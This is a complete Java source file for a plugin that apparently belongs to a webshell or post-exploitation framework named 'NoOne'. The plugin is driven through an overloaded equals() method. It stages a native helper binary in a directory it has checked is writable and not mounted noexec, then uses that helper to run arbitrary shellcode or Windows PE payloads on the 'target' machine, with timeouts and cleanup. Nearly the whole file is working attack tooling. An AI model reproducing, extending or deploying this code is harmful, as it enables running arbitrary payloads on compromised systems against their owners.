import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.util.Map;

/**
 * NoOne isolated native helper runner (native.loader.helper v1.0.0) backing native.loader v1.0.0.
 *
 * Stages the verified platform helper binary into a writable non-noexec staging directory,
 * launches it as an isolated child process with the NNHP binary stdin length-framed protocol,
 * drains stdout & stderr concurrently under a SHARED 160 KiB combined budget, enforces
 * timeout with Unix process-group kill (best-effort) + Process.destroy(), and reports
 * crash/exit status without crashing the target JVM.
 *
 * Single top-level class, Java 1.5 compatible (major 49.0), zero inner/anonymous classes.
 */
public final class JavaCodeExecNativeHelperPlugin implements Runnable {

    private static final int NNHP_MODE_PROBE = 1;
    private static final int NNHP_MODE_SHELLCODE = 2;
    private static final int NNHP_MODE_PE = 3;
    private static final int MAX_COMBINED_OUTPUT_BYTES = 160 * 1024;
    private static final int MAX_FILE_PAYLOAD_BYTES = 16 * 1024 * 1024;
    private static final int DEFAULT_TIMEOUT_MS = 10000;
    private static final int MAX_TIMEOUT_MS = 60000;
    private static final String HEX = "0123456789abcdef";

    // Dispatcher role
    private volatile Object hostRef;
    private volatile File stagedHelperFile;
    private volatile String stagedHelperSha;
    private volatile File stagedHelperDir;

    // Stream drainer / waiter role
    private final int role; // 1 = stream drain, 2 = process wait
    private final InputStream drainIn;
    private final ByteArrayOutputStream drainOut;
    private final int[] sharedRemaining;
    private final boolean[] sharedTruncated;
    private final Object sharedLock;
    private final Process waitProc;
    private volatile boolean waitDone;
    private volatile int waitExitCode;

    public JavaCodeExecNativeHelperPlugin() {
        this.role = 0;
        this.drainIn = null;
        this.drainOut = null;
        this.sharedRemaining = null;
        this.sharedTruncated = null;
        this.sharedLock = null;
        this.waitProc = null;
    }

    private JavaCodeExecNativeHelperPlugin(
            InputStream drainIn,
            ByteArrayOutputStream drainOut,
            int[] sharedRemaining,
            boolean[] sharedTruncated,
            Object sharedLock) {
        this.role = 1;
        this.drainIn = drainIn;
        this.drainOut = drainOut;
        this.sharedRemaining = sharedRemaining;
        this.sharedTruncated = sharedTruncated;
        this.sharedLock = sharedLock;
        this.waitProc = null;
    }

    private JavaCodeExecNativeHelperPlugin(Process waitProc) {
        this.role = 2;
        this.drainIn = null;
        this.drainOut = null;
        this.sharedRemaining = null;
        this.sharedTruncated = null;
        this.sharedLock = null;
        this.waitProc = waitProc;
    }

    public void run() {
        if (role == 1) {
            byte[] buf = new byte[4096];
            try {
                int n;
                while ((n = drainIn.read(buf)) >= 0) {
                    if (n == 0) continue;
                    synchronized (sharedLock) {
                        int rem = sharedRemaining[0];
                        if (rem <= 0) {
                            sharedTruncated[0] = true;
                        } else if (n > rem) {
                            drainOut.write(buf, 0, rem);
                            sharedRemaining[0] = 0;
                            sharedTruncated[0] = true;
                        } else {
                            drainOut.write(buf, 0, n);
                            sharedRemaining[0] = rem - n;
                        }
                    }
                }
            } catch (Throwable ignored) {}
            return;
        }
        if (role == 2) {
            try {
                waitExitCode = waitProc.waitFor();
            } catch (Throwable t) {
                waitExitCode = -1;
            } finally {
                waitDone = true;
            }
        }
    }

    public boolean equals(Object obj) {
        if (obj == this) return true;
        if (!(obj instanceof Object[])) return false;
        Object[] ctx = (Object[]) obj;
        if (ctx.length < 1 || !(ctx[0] instanceof String)) return false;
        String cmd = (String) ctx[0];
        if ("host_bind".equals(cmd)) {
            if (ctx.length >= 2) this.hostRef = ctx[1];
            return true;
        }
        if ("close".equals(cmd)) {
            cleanupHelper();
            return true;
        }
        if ("exec".equals(cmd) && ctx.length >= 3 && ctx[1] instanceof Map && ctx[2] instanceof Map) {
            runExec((Map) ctx[1], (Map) ctx[2]);
            return true;
        }
        return false;
    }

    private synchronized void cleanupHelper() {
        if (stagedHelperDir != null) {
            deleteRecursive(stagedHelperDir);
            stagedHelperDir = null;
            stagedHelperFile = null;
            stagedHelperSha = null;
        }
    }

    private void runExec(Map args, Map out) {
        long started = System.currentTimeMillis();
        try {
            String action = argString(args, "action", "native_status").trim().toLowerCase();
            if ("native_status".equals(action)) {
                out.put("ok", "1");
                out.put("helper_staged", (stagedHelperFile != null && stagedHelperFile.isFile()) ? "1" : "0");
                out.put("helper_path", stagedHelperFile != null ? stagedHelperFile.getAbsolutePath() : "");
                out.put("helper_sha256", stagedHelperSha != null ? stagedHelperSha : "");
                return;
            }
            if ("native_probe".equals(action)) {
                handleProbe(args, out);
                return;
            }
            if ("exec_shellcode".equals(action)) {
                handleExecShellcode(args, out);
                return;
            }
            if ("exec_pe".equals(action)) {
                handleExecPE(args, out);
                return;
            }
            if ("inspect_pe_file".equals(action)) {
                handleInspectPEFile(args, out);
                return;
            }
            setErr(out, "invalid_action", "unsupported native helper action: " + action);
        } catch (Throwable t) {
            setErr(out, "helper_error", t.getClass().getName() + ": " + String.valueOf(t.getMessage()));
        } finally {
            if (!out.containsKey("duration_ms")) {
                out.put("duration_ms", String.valueOf(System.currentTimeMillis() - started));
            }
        }
    }

    private File ensureHelperStaged(Map args, Map out) throws Exception {
        byte[] helperBytes = args.get("helper_bytes") instanceof byte[] ? (byte[]) args.get("helper_bytes") : null;
        String helperSha = argString(args, "helper_sha256", "").trim().toLowerCase();
        String staging = argString(args, "staging_dir", "").trim();
        synchronized (this) {
            if (stagedHelperFile != null && stagedHelperFile.isFile() && helperSha.length() > 0 && helperSha.equalsIgnoreCase(stagedHelperSha)) {
                boolean insideRequested = true;
                if (staging.length() > 0) {
                    try {
                        String reqBase = new File(staging).getCanonicalPath();
                        String curPath = stagedHelperFile.getCanonicalPath();
                        insideRequested = curPath.startsWith(reqBase + File.separator);
                    } catch (Throwable t) {
                        insideRequested = false;
                    }
                }
                if (insideRequested) {
                    return stagedHelperFile;
                }
            }
        }
        if (helperBytes == null || helperBytes.length == 0) {
            setErr(out, "helper_not_available", "helper_bytes required to stage isolated native helper");
            return null;
        }
        String actualSha = sha256Hex(helperBytes);
        if (helperSha.length() > 0 && !helperSha.equalsIgnoreCase(actualSha)) {
            setErr(out, "digest_mismatch", "native helper sha256 mismatch");
            return null;
        }
        if (staging.length() == 0) staging = System.getProperty("java.io.tmpdir", "");
        File baseDir = new File(staging);
        if (!baseDir.isDirectory() || !probeWritable(baseDir)) {
            setErr(out, "staging_not_writable", "staging directory is not writable: " + staging);
            return null;
        }
        if (isLinuxNoExec(baseDir)) {
            setErr(out, "staging_noexec", "staging directory is mounted noexec: " + staging);
            return null;
        }

        String hostId = "host";
        Object host = hostRef;
        if (host != null) {
            Object[] hid = new Object[1];
            try { host.equals(new Object[]{"host_id", hid}); } catch (Throwable ignored) {}
            if (hid[0] != null) hostId = String.valueOf(hid[0]);
        }
        File dir = new File(baseDir, "noone-helper-" + hostId + "-" + randomHex(3));
        if (!dir.mkdirs() && !dir.isDirectory()) {
            setErr(out, "staging_not_writable", "cannot create helper staging dir: " + dir.getAbsolutePath());
            return null;
        }
        boolean isWin = "windows".equals(normalizeOs(System.getProperty("os.name", "")));
        String fname = isWin ? "noone-native-helper.exe" : "noone-native-helper";
        File bin = new File(dir, fname);
        FileOutputStream fos = new FileOutputStream(bin);
        try {
            fos.write(helperBytes);
        } finally {
            fos.close();
        }
        if (!isWin) {
            boolean chmodOk = false;
            try {
                Method m = File.class.getMethod("setExecutable", new Class[]{Boolean.TYPE, Boolean.TYPE});
                Object r = m.invoke(bin, new Object[]{Boolean.TRUE, Boolean.TRUE});
                chmodOk = Boolean.TRUE.equals(r);
            } catch (Throwable ignored) {}
            if (!chmodOk) {
                try {
                    Process cp = Runtime.getRuntime().exec(new String[]{"chmod", "700", bin.getAbsolutePath()});
                    cp.waitFor();
                } catch (Throwable ignored) {}
            }
        }
        if (host != null) {
            try { host.equals(new Object[]{"register_temp_dir", dir}); } catch (Throwable ignored) {}
        }
        synchronized (this) {
            cleanupHelper();
            stagedHelperDir = dir;
            stagedHelperFile = bin;
            stagedHelperSha = actualSha;
        }
        return bin;
    }

    private void handleProbe(Map args, Map out) throws Exception {
        String osName = System.getProperty("os.name", "");
        String osArch = System.getProperty("os.arch", "");
        String normOs = normalizeOs(osName);
        String normArch = normalizeArch(osArch);
        String bits = detectBits(osArch);
        String staging = argString(args, "staging_dir", "").trim();
        if (staging.length() == 0) staging = System.getProperty("java.io.tmpdir", "");
        File stagingDir = new File(staging);
        boolean writable = probeWritable(stagingDir);
        boolean noExec = isLinuxNoExec(stagingDir);

        out.put("ok", "1");
        out.put("os_name", osName);
        out.put("os_arch", osArch);
        out.put("target_os", normOs);
        out.put("target_arch", normArch);
        out.put("target_bits", bits);
        out.put("staging_dir", staging);
        out.put("staging_writable", writable ? "1" : "0");
        out.put("staging_noexec", noExec ? "1" : "0");
        out.put("helper_staged", (stagedHelperFile != null && stagedHelperFile.isFile()) ? "1" : "0");

        if (isTrue(argString(args, "verify_helper", "0")) || args.get("helper_bytes") instanceof byte[]) {
            File bin = ensureHelperStaged(args, out);
            if (bin == null) return;
            runHelperFrame(bin, NNHP_MODE_PROBE, 0, 0, new byte[0], new byte[0], 5000, out);
            out.put("helper_path", bin.getAbsolutePath());
            out.put("helper_sha256", stagedHelperSha);
        }
    }

    private void handleExecShellcode(Map args, Map out) throws Exception {
        String targetOs = normalizeOs(System.getProperty("os.name", ""));
        String targetArch = normalizeArch(System.getProperty("os.arch", ""));
        String targetBits = detectBits(System.getProperty("os.arch", ""));
        String declOs = normalizeOs(argString(args, "declared_os", ""));
        String declArch = normalizeArch(argString(args, "declared_arch", ""));
        String declBits = argString(args, "declared_bits", "").trim();

        if (declOs.length() == 0 || declArch.length() == 0 || declBits.length() == 0) {
            setErr(out, "platform_mismatch", "declared_os, declared_arch, and declared_bits are required");
            return;
        }
        if (!targetOs.equals(declOs) || !targetArch.equals(declArch) || !targetBits.equals(declBits)) {
            setErr(out, "platform_mismatch",
                    "declared triple " + declOs + "/" + declArch + "/" + declBits +
                    " does not match target " + targetOs + "/" + targetArch + "/" + targetBits);
            return;
        }

        byte[] payload = resolvePayload(args, out);
        if (payload == null) return;
        File bin = ensureHelperStaged(args, out);
        if (bin == null) return;
        int entryOffset = parseInt(argString(args, "entry_offset", "0"), 0);
        byte[] argBytes = args.get("arg_bytes") instanceof byte[] ? (byte[]) args.get("arg_bytes") : utf8Bytes(argString(args, "arg_text", ""));
        int timeoutMs = parseTimeoutMs(argString(args, "timeout_ms", ""));
        runHelperFrame(bin, NNHP_MODE_SHELLCODE, 0, entryOffset, payload, argBytes, timeoutMs, out);
        out.put("execution_mode", "helper");
        out.put("payload_bytes", String.valueOf(payload.length));
    }

    private void handleInspectPEFile(Map args, Map out) throws Exception {
        String path = argString(args, "payload_path", "").trim();
        if (path.length() == 0 || path.indexOf('\0') >= 0) {
            setErr(out, "invalid_argument", "valid payload_path is required");
            return;
        }
        File f = new File(path);
        if (!f.isFile()) {
            setErr(out, "not_found", "payload file not found: " + path);
            return;
        }
        long fileLen = f.length();
        if (fileLen <= 0L || fileLen > MAX_FILE_PAYLOAD_BYTES) {
            setErr(out, "payload_too_large", "payload file size " + fileLen + " exceeds 16 MiB limit");
            return;
        }
        byte[] hdr = new byte[(int) Math.min(fileLen, 4096L)];
        FileInputStream fis = new FileInputStream(f);
        int hdrRead = 0;
        try {
            while (hdrRead < hdr.length) {
                int n = fis.read(hdr, hdrRead, hdr.length - hdrRead);
                if (n < 0) break;
                hdrRead += n;
            }
        } finally {
            fis.close();
        }
        if (hdrRead < 64 || hdr[0] != 'M' || hdr[1] != 'Z') {
            setErr(out, "invalid_payload", "missing MZ header in PE image");
            return;
        }
        long peOff = ((long) (hdr[60] & 0xFF))
                | ((long) (hdr[61] & 0xFF) << 8)
                | ((long) (hdr[62] & 0xFF) << 16)
                | ((long) (hdr[63] & 0xFF) << 24);
        if (peOff <= 0L || peOff + 6L > fileLen) {
            setErr(out, "invalid_payload", "invalid e_lfanew offset in PE image");
            return;
        }
        byte[] sig = new byte[6];
        if (peOff + 6L <= (long) hdrRead) {
            System.arraycopy(hdr, (int) peOff, sig, 0, 6);
        } else {
            FileInputStream fis2 = new FileInputStream(f);
            try {
                long skipped = 0L;
                while (skipped < peOff) {
                    long s = fis2.skip(peOff - skipped);
                    if (s <= 0L) {
                        if (fis2.read() < 0) break;
                        skipped += 1L;
                    } else {
                        skipped += s;
                    }
                }
                int got = 0;
                while (got < 6) {
                    int n = fis2.read(sig, got, 6 - got);
                    if (n < 0) break;
                    got += n;
                }
                if (got < 6) {
                    setErr(out, "invalid_payload", "truncated PE signature");
                    return;
                }
            } finally {
                fis2.close();
            }
        }
        if (sig[0] != 'P' || sig[1] != 'E' || sig[2] != 0 || sig[3] != 0) {
            setErr(out, "invalid_payload", "missing PE signature");
            return;
        }
        int machine = (sig[4] & 0xFF) | ((sig[5] & 0xFF) << 8);
        if (machine == 0x8664) {
            out.put("ok", "1");
            out.put("pe_arch", "x86_64");
            return;
        }
        if (machine == 0x014c) {
            out.put("ok", "1");
            out.put("pe_arch", "x86");
            return;
        }
        setErr(out, "unsupported_platform", "unsupported PE machine 0x" + Integer.toHexString(machine));
    }

    private void handleExecPE(Map args, Map out) throws Exception {
        String targetOs = normalizeOs(System.getProperty("os.name", ""));
        if (!"windows".equals(targetOs)) {
            setErr(out, "unsupported_platform", "Windows PE execution requires a Windows target JVM (detected: " + targetOs + ")");
            return;
        }
        byte[] payload = resolvePayload(args, out);
        if (payload == null) return;
        File bin = ensureHelperStaged(args, out);
        if (bin == null) return;
        String exportName = argString(args, "export_name", "").trim();
        byte[] argBytes = exportName.length() > 0 ? utf8Bytes(exportName) : new byte[0];
        int flags = exportName.length() > 0 ? 2 : 0;
        int timeoutMs = parseTimeoutMs(argString(args, "timeout_ms", ""));
        runHelperFrame(bin, NNHP_MODE_PE, flags, 0, payload, argBytes, timeoutMs, out);
        out.put("execution_mode", "helper");
        out.put("payload_bytes", String.valueOf(payload.length));
    }

    private byte[] resolvePayload(Map args, Map out) throws Exception {
        if (args.get("payload") instanceof byte[]) {
            byte[] p = (byte[]) args.get("payload");
            if (p.length == 0 || p.length > MAX_FILE_PAYLOAD_BYTES) {
                setErr(out, "payload_too_large", "payload size out of bounds (1.." + MAX_FILE_PAYLOAD_BYTES + ")");
                return null;
            }
            return p;
        }
        String path = argString(args, "payload_path", "").trim();
        if (path.length() > 0) {
            if (path.indexOf('\0') >= 0) {
                setErr(out, "invalid_argument", "NUL byte in payload_path");
                return null;
            }
            File f = new File(path);
            if (!f.isFile()) {
                setErr(out, "not_found", "payload file not found: " + path);
                return null;
            }
            long len = f.length();
            if (len <= 0L || len > MAX_FILE_PAYLOAD_BYTES) {
                setErr(out, "payload_too_large", "payload file size " + len + " exceeds 16 MiB limit");
                return null;
            }
            ByteArrayOutputStream bos = new ByteArrayOutputStream((int) len);
            FileInputStream fis = new FileInputStream(f);
            try {
                byte[] buf = new byte[8192];
                int n;
                while ((n = fis.read(buf)) >= 0) bos.write(buf, 0, n);
            } finally {
                fis.close();
            }
            return bos.toByteArray();
        }
        setErr(out, "invalid_argument", "payload bytes or payload_path required");
        return null;
    }

    private void runHelperFrame(File bin, int mode, int flags, int entryOffset, byte[] payload, byte[] argBytes, int timeoutMs, Map out) throws Exception {
        ProcessBuilder pb = new ProcessBuilder(new String[]{bin.getAbsolutePath()});
        Process proc = pb.start();

        ByteArrayOutputStream stdoutBuf = new ByteArrayOutputStream();
        ByteArrayOutputStream stderrBuf = new ByteArrayOutputStream();
        int[] sharedRem = new int[]{MAX_COMBINED_OUTPUT_BYTES};
        boolean[] sharedTrunc = new boolean[]{false};
        Object sharedLock = new Object();

        Thread tOut = new Thread(new JavaCodeExecNativeHelperPlugin(proc.getInputStream(), stdoutBuf, sharedRem, sharedTrunc, sharedLock), "noone-helper-stdout");
        Thread tErr = new Thread(new JavaCodeExecNativeHelperPlugin(proc.getErrorStream(), stderrBuf, sharedRem, sharedTrunc, sharedLock), "noone-helper-stderr");
        tOut.setDaemon(true);
        tErr.setDaemon(true);
        tOut.start();
        tErr.start();

        OutputStream stdin = proc.getOutputStream();
        try {
            byte[] hdr = new byte[20];
            hdr[0] = 'N'; hdr[1] = 'N'; hdr[2] = 'H'; hdr[3] = 'P';
            hdr[4] = 1;
            hdr[5] = (byte) mode;
            writeBE16(hdr, 6, flags);
            writeBE32(hdr, 8, entryOffset);
            writeBE32(hdr, 12, payload.length);
            writeBE32(hdr, 16, argBytes.length);
            stdin.write(hdr);
            if (payload.length > 0) stdin.write(payload);
            if (argBytes.length > 0) stdin.write(argBytes);
            stdin.flush();
        } catch (Throwable ignored) {
            // Helper may exit early before reading full stdin; drain outputs below.
        } finally {
            try { stdin.close(); } catch (Throwable ignored) {}
        }

        JavaCodeExecNativeHelperPlugin waiter = new JavaCodeExecNativeHelperPlugin(proc);
        Thread tWait = new Thread(waiter, "noone-helper-wait");
        tWait.setDaemon(true);
        tWait.start();
        try {
            tWait.join((long) timeoutMs);
        } catch (InterruptedException ie) {
            Thread.currentThread().interrupt();
        }

        boolean timedOut = !waiter.waitDone;
        int exitCode = -1;
        if (timedOut) {
            killProcessTree(proc);
            try { tWait.join(500L); } catch (Throwable ignored) {}
        } else {
            exitCode = waiter.waitExitCode;
        }
        try { tOut.join(500L); } catch (Throwable ignored) {}
        try { tErr.join(500L); } catch (Throwable ignored) {}

        String stdoutStr = bytesToUtf8(stdoutBuf.toByteArray());
        String stderrStr = bytesToUtf8(stderrBuf.toByteArray());
        boolean crashed = (!timedOut && (exitCode >= 128 || exitCode < 0));
        if (exitCode == 64 || exitCode == 65 || exitCode == 66 || exitCode == 67 || exitCode == 68) {
            crashed = false;
        }

        out.put("exit_code", String.valueOf(exitCode));
        out.put("stdout", stdoutStr);
        out.put("stderr", stderrStr);
        out.put("truncated", sharedTrunc[0] ? "1" : "0");
        out.put("timed_out", timedOut ? "1" : "0");
        out.put("crashed", crashed ? "1" : "0");
        out.put("output_bytes", String.valueOf(stdoutBuf.size() + stderrBuf.size()));

        if (timedOut) {
            setErr(out, "execution_timeout", "isolated helper timed out after " + timeoutMs + " ms and was terminated");
            return;
        }
        if (stderrStr.startsWith("NNHP_ERR:")) {
            int c1 = stderrStr.indexOf(':', 9);
            if (c1 > 9) {
                String ec = stderrStr.substring(9, c1).trim();
                String em = stderrStr.substring(c1 + 1).trim();
                setErr(out, ec, em);
                return;
            }
        }
        out.put("ok", "1");
    }

    private static void killProcessTree(Process proc) {
        try {
            if (!"windows".equals(normalizeOs(System.getProperty("os.name", "")))) {
                long pid = extractUnixPid(proc);
                if (pid > 1L) {
                    try {
                        Process kp = Runtime.getRuntime().exec(new String[]{"kill", "-KILL", "--", "-" + pid});
                        kp.waitFor();
                    } catch (Throwable ignored) {}
                }
            }
        } catch (Throwable ignored) {}
        try { proc.destroy(); } catch (Throwable ignored) {}
    }

    private static long extractUnixPid(Process proc) {
        try {
            Method m = proc.getClass().getMethod("pid", new Class[0]);
            Object v = m.invoke(proc, new Object[0]);
            if (v instanceof Number) return ((Number) v).longValue();
        } catch (Throwable ignored) {}
        try {
            Field f = proc.getClass().getDeclaredField("pid");
            f.setAccessible(true);
            Object v = f.get(proc);
            if (v instanceof Number) return ((Number) v).longValue();
        } catch (Throwable ignored) {}
        return -1L;
    }

    // ==================== Utilities ====================

    private static String normalizeOs(String raw) {
        String s = raw == null ? "" : raw.trim().toLowerCase();
        if (s.indexOf("mac") >= 0 || s.indexOf("darwin") >= 0 || s.indexOf("os x") >= 0) return "darwin";
        if (s.indexOf("win") >= 0) return "windows";
        if (s.indexOf("linux") >= 0) return "linux";
        return s;
    }

    private static String normalizeArch(String raw) {
        String s = raw == null ? "" : raw.trim().toLowerCase();
        if ("amd64".equals(s) || "x86_64".equals(s) || "x64".equals(s)) return "x86_64";
        if ("aarch64".equals(s) || "arm64".equals(s)) return "aarch64";
        if ("x86".equals(s) || "i386".equals(s) || "i486".equals(s) || "i586".equals(s) || "i686".equals(s)) return "x86";
        return s;
    }

    private static String detectBits(String osArch) {
        String model = System.getProperty("sun.arch.data.model", "").trim();
        if ("32".equals(model) || "64".equals(model)) return model;
        String lower = osArch == null ? "" : osArch.toLowerCase();
        if (lower.indexOf("64") >= 0) return "64";
        return "32";
    }

    private static boolean probeWritable(File dir) {
        if (dir == null || !dir.isDirectory()) return false;
        File p = null;
        try {
            p = File.createTempFile("noone-hlp-probe-", ".tmp", dir);
            FileOutputStream fos = new FileOutputStream(p);
            fos.write(1);
            fos.close();
            return true;
        } catch (Throwable t) {
            return false;
        } finally {
            if (p != null) p.delete();
        }
    }

    private static boolean isLinuxNoExec(File dir) {
        if (dir == null) return false;
        String os = System.getProperty("os.name", "").toLowerCase();
        if (os.indexOf("linux") < 0) return false;
        String target;
        try { target = dir.getCanonicalPath(); } catch (Throwable t) { target = dir.getAbsolutePath(); }
        File f = new File("/proc/self/mountinfo");
        boolean mi = true;
        if (!f.isFile() || !f.canRead()) { f = new File("/proc/mounts"); mi = false; }
        if (!f.isFile() || !f.canRead()) return false;
        BufferedReader br = null;
        int bestLen = -1;
        boolean bestNoExec = false;
        try {
            br = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
            String line;
            while ((line = br.readLine()) != null) {
                String mp = null;
                String opts = null;
                if (mi) {
                    String[] parts = line.split(" ");
                    if (parts.length >= 6) {
                        mp = unescapeMountPath(parts[4]);
                        opts = parts[5];
                        int sep = line.indexOf(" - ");
                        if (sep > 0) {
                            String[] after = line.substring(sep + 3).split(" ");
                            if (after.length >= 3) opts = opts + "," + after[2];
                        }
                    }
                } else {
                    String[] parts = line.split(" ");
                    if (parts.length >= 4) {
                        mp = unescapeMountPath(parts[1]);
                        opts = parts[3];
                    }
                }
                if (mp == null || opts == null) continue;
                boolean match = "/".equals(mp) ? target.startsWith("/") : (target.equals(mp) || target.startsWith(mp + "/"));
                if (match && mp.length() > bestLen) {
                    bestLen = mp.length();
                    bestNoExec = hasNoExecOption(opts);
                }
            }
        } catch (Throwable ignored) {
        } finally {
            if (br != null) { try { br.close(); } catch (Throwable ignored) {} }
        }
        return bestNoExec;
    }

    private static boolean hasNoExecOption(String opts) {
        if (opts == null) return false;
        String[] tokens = opts.split(",");
        for (int i = 0; i < tokens.length; i++) {
            if ("noexec".equals(tokens[i].trim())) return true;
        }
        return false;
    }

    private static String unescapeMountPath(String raw) {
        if (raw == null) return "";
        if (raw.indexOf('\\') < 0) return raw;
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < raw.length(); i++) {
            char c = raw.charAt(i);
            if (c == '\\' && i + 3 < raw.length()) {
                try {
                    sb.append((char) Integer.parseInt(raw.substring(i + 1, i + 4), 8));
                    i += 3;
                    continue;
                } catch (Throwable ignored) {}
            }
            sb.append(c);
        }
        return sb.toString();
    }

    private static void deleteRecursive(File f) {
        if (f == null || !f.exists()) return;
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) {
                for (int i = 0; i < kids.length; i++) deleteRecursive(kids[i]);
            }
        }
        if (!f.delete()) {
            try { f.deleteOnExit(); } catch (Throwable ignored) {}
        }
    }

    private static void writeBE16(byte[] b, int off, int v) {
        b[off] = (byte) ((v >>> 8) & 0xFF);
        b[off + 1] = (byte) (v & 0xFF);
    }

    private static void writeBE32(byte[] b, int off, int v) {
        b[off] = (byte) ((v >>> 24) & 0xFF);
        b[off + 1] = (byte) ((v >>> 16) & 0xFF);
        b[off + 2] = (byte) ((v >>> 8) & 0xFF);
        b[off + 3] = (byte) (v & 0xFF);
    }

    private static String sha256Hex(byte[] data) {
        try { return hexEncode(MessageDigest.getInstance("SHA-256").digest(data)); }
        catch (Exception e) { throw new RuntimeException(e); }
    }

    private static String randomHex(int n) {
        byte[] b = new byte[n];
        new SecureRandom().nextBytes(b);
        return hexEncode(b);
    }

    private static String hexEncode(byte[] b) {
        StringBuffer sb = new StringBuffer(b.length * 2);
        for (int i = 0; i < b.length; i++) {
            int v = b[i] & 0xff;
            sb.append(HEX.charAt(v >>> 4));
            sb.append(HEX.charAt(v & 0x0f));
        }
        return sb.toString();
    }

    private static byte[] utf8Bytes(String s) {
        try { return s.getBytes("UTF-8"); } catch (Throwable t) { return s.getBytes(); }
    }

    private static String bytesToUtf8(byte[] b) {
        try { return new String(b, "UTF-8"); } catch (Throwable t) { return new String(b); }
    }

    private static int parseTimeoutMs(String raw) {
        int v = parseInt(raw, DEFAULT_TIMEOUT_MS);
        if (v < 100) v = DEFAULT_TIMEOUT_MS;
        if (v > MAX_TIMEOUT_MS) v = MAX_TIMEOUT_MS;
        return v;
    }

    private static boolean isTrue(String s) {
        return "1".equals(s) || "true".equalsIgnoreCase(s);
    }

    private static int parseInt(String s, int def) {
        try { return Integer.parseInt(s.trim()); } catch (Throwable t) { return def; }
    }

    private static String argString(Map args, String key, String def) {
        Object v = args.get(key);
        if (v == null) return def;
        if (v instanceof byte[]) return bytesToUtf8((byte[]) v);
        return String.valueOf(v);
    }

    private static void setErr(Map out, String code, String msg) {
        out.put("ok", "0");
        out.put("error_code", code);
        out.put("error_message", msg == null ? code : msg);
    }
}
